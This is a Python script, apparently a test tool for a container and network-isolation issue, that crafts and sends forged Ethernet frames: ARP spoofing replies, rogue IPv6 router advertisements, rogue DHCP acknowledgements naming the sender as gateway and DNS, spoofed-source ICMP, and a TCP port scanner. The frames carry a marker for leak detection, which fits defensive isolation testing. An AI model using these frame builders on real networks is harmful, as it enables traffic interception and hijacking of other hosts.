#!/usr/bin/env python3
"""WIRE=1 (Issue #43): forged frames on a wire, as root in a container that holds the wire's NIC
(sandbox, or a nested --privileged container on its network) would send them.

Standard library only (python3 3.9+): the frame builders are also used by kit.py's launcher on
the Mac, which sends them on a spare cable's far end. Every frame carries MARKER, so a capture
anywhere else can tell these frames from ordinary traffic.

  wire-attack.py send IF KIND [--src-mac M] [--dst-mac M] [--src-ip A] [--dst-ip A] [--claim-ip A]
                 [--claim-mac M] [--count N]
      KIND: icmp (an echo request, any source), arp-claim (gratuitous replies: claim-ip is at
      claim-mac), arp-reply (one reply to dst-mac/dst-ip: claim-ip is at claim-mac), ra (a router
      advertisement: default router, prefix 2001:db8:43::/64), dhcp (a DHCPACK from port 67:
      10.100.N.66, router and DNS = src-ip), raw (an Ethernet frame of type 0x88b5 to dst-mac)
  wire-attack.py send-ip SRC DST [--count N]   an ICMP echo with a forged source through the
      kernel's routing (a raw IP socket): what a nested container behind docker0 sends
  wire-attack.py listen IF SECONDS       prints "marker <frames with MARKER> frames <all frames>"
  wire-attack.py ports HOST PORT...      TCP connect to each (HOST may be fe80::x%IF): "PORT open|closed|filtered"
  wire-attack.py lladdr MAC              the EUI-64 link-local address of that MAC
"""

import argparse
import socket
import struct
import sys
import time

MARKER = b"SEKIMORE-WIRE-43"
BCAST = "ff:ff:ff:ff:ff:ff"
ETH_IP, ETH_ARP, ETH_IP6, ETH_TEST = 0x0800, 0x0806, 0x86DD, 0x88B5
RA_PREFIX = "2001:db8:43::"


def mac_b(m):
    return bytes.fromhex(m.replace(":", ""))


def mac_s(b):
    return ":".join("%02x" % x for x in b)


def csum(b):
    if len(b) % 2:
        b += b"\0"
    s = sum(struct.unpack("!%dH" % (len(b) // 2), b))
    s = (s >> 16) + (s & 0xFFFF)
    s += s >> 16
    return ~s & 0xFFFF


def eth(dst, src, etype, payload):
    return mac_b(dst) + mac_b(src) + struct.pack("!H", etype) + payload


def ipv4(src, dst, proto, payload, ttl=64):
    h = struct.pack("!BBHHHBBH4s4s", 0x45, 0, 20 + len(payload), 0x4343, 0, ttl, proto, 0,
                    socket.inet_aton(src), socket.inet_aton(dst))
    return h[:10] + struct.pack("!H", csum(h)) + h[12:] + payload


def icmp_echo(src_mac, dst_mac, src_ip, dst_ip):
    body = struct.pack("!BBHHH", 8, 0, 0, 0x4343, 1) + MARKER
    body = body[:2] + struct.pack("!H", csum(body)) + body[4:]
    return eth(dst_mac, src_mac, ETH_IP, ipv4(src_ip, dst_ip, 1, body))


def arp(op, dst_mac, src_mac, sha, spa, tha, tpa):
    p = struct.pack("!HHBBH6s4s6s4s", 1, ETH_IP, 6, 4, op, mac_b(sha), socket.inet_aton(spa),
                    mac_b(tha), socket.inet_aton(tpa))
    return eth(dst_mac, src_mac, ETH_ARP, p + MARKER)


def lladdr(mac):
    b = bytearray(mac_b(mac))
    b[0] ^= 0x02
    eui = bytes(b[:3]) + b"\xff\xfe" + bytes(b[3:])
    return "fe80::" + ":".join("%x" % v for v in struct.unpack("!4H", eui))


def icmp6_csum(src, dst, payload):
    ph = socket.inet_pton(socket.AF_INET6, src) + socket.inet_pton(socket.AF_INET6, dst) + struct.pack("!I3xB", len(payload), 58)
    return csum(ph + payload)


def router_adv(src_mac):
    src = lladdr(src_mac)
    dst = "ff02::1"
    # hop limit 64, flags 0, router lifetime 9000 s, reachable 0, retrans 0
    ra = struct.pack("!BBHBBHII", 134, 0, 0, 64, 0, 9000, 0, 0)
    # source link-layer address option
    ra += struct.pack("!BB6s", 1, 1, mac_b(src_mac))
    # prefix information: /64, on-link + autonomous, valid / preferred 86400
    ra += struct.pack("!BBBBIII16s", 3, 4, 64, 0xC0, 86400, 86400, 0, socket.inet_pton(socket.AF_INET6, RA_PREFIX))
    # route information option for ::/0 is not needed: the router lifetime makes it the default
    # MARKER in an unknown option (type 200, length in 8-octet units): hosts skip unknown options
    pad = MARKER + b"\0" * ((8 - (2 + len(MARKER)) % 8) % 8)
    ra += struct.pack("!BB", 200, (2 + len(pad)) // 8) + pad
    ra = ra[:2] + struct.pack("!H", icmp6_csum(src, dst, ra)) + ra[4:]
    ip6 = struct.pack("!IHBB16s16s", 0x60000000, len(ra), 58, 255,
                      socket.inet_pton(socket.AF_INET6, src), socket.inet_pton(socket.AF_INET6, dst))
    return eth("33:33:00:00:00:01", src_mac, ETH_IP6, ip6 + ra)


def dhcp_ack(src_mac, src_ip, yiaddr):
    bootp = struct.pack("!BBBBIHH4s4s4s4s16s64s128s", 2, 1, 6, 0, 0x43434343, 0, 0x8000,
                        b"\0" * 4, socket.inet_aton(yiaddr), socket.inet_aton(src_ip), b"\0" * 4,
                        b"\0" * 16, b"\0" * 64, b"\0" * 128)
    opts = b"\x63\x82\x53\x63"
    opts += b"\x35\x01\x05"                                  # DHCPACK
    opts += b"\x36\x04" + socket.inet_aton(src_ip)           # server id
    opts += b"\x33\x04" + struct.pack("!I", 86400)           # lease
    opts += b"\x01\x04" + socket.inet_aton("255.255.255.0")  # mask
    opts += b"\x03\x04" + socket.inet_aton(src_ip)           # router
    opts += b"\x06\x04" + socket.inet_aton(src_ip)           # DNS
    opts += bytes([224, len(MARKER)]) + MARKER + b"\xff"     # site-specific option 224: the marker
    udp = struct.pack("!HHHH", 67, 68, 8 + len(bootp + opts), 0) + bootp + opts
    return eth(BCAST, src_mac, ETH_IP, ipv4(src_ip, "255.255.255.255", 17, udp))


def raw(src_mac, dst_mac):
    return eth(dst_mac, src_mac, ETH_TEST, MARKER + b"\0" * 30)


def build(kind, a):
    if kind == "icmp":
        return [icmp_echo(a.src_mac, a.dst_mac, a.src_ip, a.dst_ip)]
    if kind == "arp-claim":
        return [arp(2, BCAST, a.src_mac, a.claim_mac or a.src_mac, a.claim_ip, BCAST, a.claim_ip)]
    if kind == "arp-reply":
        return [arp(2, a.dst_mac, a.src_mac, a.claim_mac or a.src_mac, a.claim_ip, a.dst_mac, a.dst_ip)]
    if kind == "ra":
        return [router_adv(a.src_mac)]
    if kind == "dhcp":
        net = a.src_ip.rsplit(".", 1)[0]
        return [dhcp_ack(a.src_mac, a.src_ip, net + ".66")]
    if kind == "raw":
        return [raw(a.src_mac, a.dst_mac)]
    raise SystemExit("unknown kind %s" % kind)


def cmd_send(a):
    s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW)
    s.bind((a.iface, 0))
    own = mac_s(s.getsockname()[4])
    a.src_mac = a.src_mac or own
    a.dst_mac = a.dst_mac or BCAST
    frames = build(a.kind, a)
    for _ in range(a.count):
        for f in frames:
            s.send(f)
        time.sleep(0.05)
    print("sent %d %s from %s" % (a.count * len(frames), a.kind, a.src_mac))


def cmd_send_ip(a):
    s = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_RAW)
    body = struct.pack("!BBHHH", 8, 0, 0, 0x4343, 2) + MARKER
    body = body[:2] + struct.pack("!H", csum(body)) + body[4:]
    pkt = ipv4(a.src, a.dst, 1, body)
    for _ in range(a.count):
        s.sendto(pkt, (a.dst, 0))
        time.sleep(0.05)
    print("sent %d ICMP from %s to %s" % (a.count, a.src, a.dst))


def cmd_listen(a):
    s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(0x0003))
    s.bind((a.iface, 0))
    s.settimeout(0.2)
    end = time.time() + a.seconds
    n = m = 0
    while time.time() < end:
        try:
            f = s.recv(65535)
        except socket.timeout:
            continue
        n += 1
        if MARKER in f:
            m += 1
    print("marker %d frames %d" % (m, n))


def cmd_ports(a):
    host = a.host
    fam = socket.AF_INET6 if ":" in host else socket.AF_INET
    for p in a.ports:
        info = socket.getaddrinfo(host, p, fam, socket.SOCK_STREAM)[0]
        c = socket.socket(fam, socket.SOCK_STREAM)
        c.settimeout(a.timeout)
        try:
            c.connect(info[4])
            st = "open"
        except socket.timeout:
            st = "filtered"
        except ConnectionRefusedError:
            st = "closed"
        except OSError as e:
            st = "error:%s" % e.errno
        finally:
            c.close()
        print("%d %s" % (p, st))


def main(argv=None):
    ap = argparse.ArgumentParser()
    sub = ap.add_subparsers(dest="cmd")
    s = sub.add_parser("send")
    s.add_argument("iface")
    s.add_argument("kind")
    for o in ("--src-mac", "--dst-mac", "--src-ip", "--dst-ip", "--claim-ip", "--claim-mac"):
        s.add_argument(o, default="")
    s.add_argument("--count", type=int, default=3)
    si = sub.add_parser("send-ip")
    si.add_argument("src")
    si.add_argument("dst")
    si.add_argument("--count", type=int, default=3)
    li = sub.add_parser("listen")
    li.add_argument("iface")
    li.add_argument("seconds", type=float)
    p = sub.add_parser("ports")
    p.add_argument("host")
    p.add_argument("ports", type=int, nargs="+")
    p.add_argument("--timeout", type=float, default=2.0)
    ll = sub.add_parser("lladdr")
    ll.add_argument("mac")
    a = ap.parse_args(argv)
    if a.cmd == "send":
        cmd_send(a)
    elif a.cmd == "send-ip":
        cmd_send_ip(a)
    elif a.cmd == "listen":
        cmd_listen(a)
    elif a.cmd == "ports":
        cmd_ports(a)
    elif a.cmd == "lladdr":
        print(lladdr(a.mac))
    else:
        ap.print_help()
        return 2
    return 0


if __name__ == "__main__":
    sys.exit(main())
